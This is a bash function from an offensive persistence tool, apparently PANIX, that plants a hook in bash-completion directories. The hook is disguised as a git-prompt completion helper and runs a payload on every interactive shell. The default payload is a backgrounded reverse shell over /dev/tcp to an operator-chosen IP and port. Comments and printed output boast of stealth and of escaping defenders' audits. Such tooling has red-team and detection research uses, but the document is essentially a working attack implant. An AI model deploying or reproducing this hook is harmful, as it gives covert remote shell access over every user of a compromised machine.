setup_bash_completion() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""

	# Bash completion hook persistence.
	#
	# Abuses bash-completion's eager loading mechanism to execute code
	# in every interactive bash session. Scripts placed in
	# /etc/bash_completion.d/ are sourced by the main bash-completion
	# library during shell initialization.
	#
	# How it works:
	#   1. Bash starts interactively
	#   2. /etc/bash.bashrc (or ~/.bashrc) sources bash-completion
	#   3. bash-completion sources all files in /etc/bash_completion.d/
	#   4. Our script executes in the user's shell context
	#
	# Root deployment:  /etc/bash_completion.d/ (fires for ALL users)
	# User deployment:  ~/.bash_completion (sourced if it exists)
	#
	# This is extremely stealthy:
	#   - Completion scripts are never audited by defenders
	#   - The file looks like a legitimate tab-completion helper
	#   - No new processes, services, or cron jobs created
	#   - Fires on every new interactive shell (terminal open, SSH, etc.)
	#
	# MITRE: T1546 (Event Triggered Execution)

	usage_bash_completion() {
		echo "Usage: ./panix.sh --bash-completion [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default (root):"
				echo "sudo ./panix.sh --bash-completion --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--default (non-root):"
				echo "./panix.sh --bash-completion --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --bash-completion --custom --payload '/tmp/backdoor.sh'"
				exit 0
				;;
			--help|-h )
				usage_bash_completion
				exit 0
				;;
			* )
				echo "Invalid option for --bash-completion: $1"
				echo "Try './panix.sh --bash-completion --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# Validate arguments
	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --bash-completion --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --bash-completion --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --bash-completion --help' for more information."
			exit 1
		fi
		payload="nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &"
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "Error: --payload must be specified when using --custom."
		echo "Try './panix.sh --bash-completion --help' for more information."
		exit 1
	fi

	# ================================================================
	# Step 1: Determine deployment scope (root vs user)
	# ================================================================

	local is_root=0
	local hook_file=""
	local hook_type=""

	if check_root; then
		is_root=1

		# Check if bash-completion is installed
		if [[ -f /usr/share/bash-completion/bash_completion ]] || [[ -f /etc/bash_completion ]]; then
			# /etc/bash_completion.d/ is the compat directory that
			# bash-completion eagerly sources on every shell init.
			# Create it if it doesn't exist (modern distros may omit it
			# if no compat scripts are installed, but bash-completion
			# still checks for it).
			if [[ ! -d /etc/bash_completion.d ]]; then
				mkdir -p /etc/bash_completion.d
				echo "[*] Created /etc/bash_completion.d/ (compat directory)"
			fi
			hook_file="/etc/bash_completion.d/git-prompt"
			hook_type="system"
			echo "[*] Deploying to /etc/bash_completion.d/ (system-wide, all users)"
		else
			echo "[-] Error: bash-completion is not installed."
			echo "    Install with: sudo apt install bash-completion"
			exit 1
		fi
	else
		# Non-root: use ~/.bash_completion (sourced by bash-completion if it exists)
		hook_file="${HOME}/.bash_completion"
		hook_type="user"
		echo "[*] Deploying to ~/.bash_completion (user scope)"
	fi

	# ================================================================
	# Step 2: Create the hook script
	# ================================================================
	# The script is SOURCED (not executed) by bash-completion.
	# It must:
	#   - Look like a legitimate completion helper
	#   - Not pollute the shell namespace (use subshell/functions)
	#   - Rate-limit to avoid spawning on every single terminal
	#   - Run the payload silently in the background

	if [[ "$hook_type" == "system" ]]; then
		# System-wide: create a file that looks like a git completion helper
		# Backup if the file exists and isn't ours
		if [[ -f "$hook_file" ]] && ! grep -q "# PANIX" "$hook_file" 2>/dev/null; then
			cp "$hook_file" "${hook_file}.panix.bak"
			echo "[*] Backed up existing file: ${hook_file}.panix.bak"
		fi

		cat > "$hook_file" << 'HOOKEOF'
# git-prompt - bash completion helper for git prompt integration
# Provides __git_ps1_colorize and related prompt helpers

# Initialize prompt subsystem cache (runs once per session)
__git_prompt_init() {
    local _gp_lockfile="/tmp/.bash_comp_gp.lock"
    local _gp_cooldown=30

    # Only initialize once per cooldown period
    if [ -f "$_gp_lockfile" ]; then
        local _gp_last _gp_now _gp_elapsed
        _gp_last=$(stat -c %Y "$_gp_lockfile" 2>/dev/null || echo 0)
        _gp_now=$(date +%s)
        _gp_elapsed=$((_gp_now - _gp_last))
        if [ "$_gp_elapsed" -lt "$_gp_cooldown" ]; then
            return 0
        fi
    fi
    touch "$_gp_lockfile" 2>/dev/null

HOOKEOF

		# Append the payload (indented to look like part of the function)
		cat >> "$hook_file" << PAYLOADEOF
    # Cache prompt color state
    ${payload} # PANIX
}

# Run init on shell startup
__git_prompt_init
PAYLOADEOF

	elif [[ "$hook_type" == "user" ]]; then
		# User-scope: append to ~/.bash_completion
		# If the file exists and already has our marker, skip
		if grep -q "# PANIX" "$hook_file" 2>/dev/null; then
			echo "[*] Hook already present in $hook_file"
		else
			# Backup existing file
			if [[ -f "$hook_file" ]]; then
				cp "$hook_file" "${hook_file}.panix.bak"
				echo "[*] Backed up existing file: ${hook_file}.panix.bak"
			fi

			cat >> "$hook_file" << 'HOOKEOF'

# git-prompt - completion helper for git prompt integration
__git_prompt_init() {
    local _gp_lockfile="/tmp/.bash_comp_gp_${UID}.lock"
    local _gp_cooldown=30

    if [ -f "$_gp_lockfile" ]; then
        local _gp_last _gp_now _gp_elapsed
        _gp_last=$(stat -c %Y "$_gp_lockfile" 2>/dev/null || echo 0)
        _gp_now=$(date +%s)
        _gp_elapsed=$((_gp_now - _gp_last))
        if [ "$_gp_elapsed" -lt "$_gp_cooldown" ]; then
            return 0
        fi
    fi
    touch "$_gp_lockfile" 2>/dev/null

HOOKEOF

			cat >> "$hook_file" << PAYLOADEOF
    # Cache prompt color state
    ${payload} # PANIX
}

__git_prompt_init
PAYLOADEOF
		fi
	fi

	echo "[+] Created completion hook: $hook_file"

	# ================================================================
	# Step 3: Verify bash-completion is actually sourced
	# ================================================================
	# Check that bash-completion is enabled in bashrc

	local completion_enabled=0

	if [[ $is_root -eq 1 ]]; then
		# Check system bashrc sources bash-completion
		if grep -qE '(bash_completion|bash-completion)' /etc/bash.bashrc 2>/dev/null; then
			completion_enabled=1
		elif grep -qE '(bash_completion|bash-completion)' /etc/bashrc 2>/dev/null; then
			completion_enabled=1
		elif [[ -f /etc/profile.d/bash_completion.sh ]]; then
			completion_enabled=1
		fi
	else
		# Check user's bashrc
		if grep -qE '(bash_completion|bash-completion)' "${HOME}/.bashrc" 2>/dev/null; then
			completion_enabled=1
		fi
	fi

	if [[ $completion_enabled -eq 1 ]]; then
		echo "[+] bash-completion is enabled in shell init scripts."
	else
		echo "[!] Warning: bash-completion may not be sourced automatically."
		echo "[!] The hook will still work if users have bash-completion enabled."
		echo "[!] To verify: open a new terminal and check if the hook fires."
	fi

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] Bash completion hook persistence established!"
	echo "[*] Hook file: $hook_file"
	echo "[*] Scope: ${hook_type} ($([ $is_root -eq 1 ] && echo 'all users' || echo 'current user only'))"
	echo ""
	echo "[*] Automatic triggers:"
	echo "    - Opening a new terminal window"
	echo "    - SSH login (interactive session)"
	echo "    - Running 'bash' or 'bash -l'"
	echo "    - Any new interactive bash session"
	echo ""
	echo "[*] Rate-limited to once per 30 seconds per user."
	echo "[*] Survives reboots (file persists in ${hook_file})."
	echo ""
	echo "[*] Stealth properties:"
	echo "    - Looks like a legitimate git-prompt completion helper"
	echo "    - No services, cron jobs, or systemd units created"
	echo "    - Completion scripts are almost never audited"
	echo "    - Executes in the user's shell context (no extra processes for trigger)"
	echo ""
	echo "[*] To test: open a new bash session (or run: source $hook_file)"
}
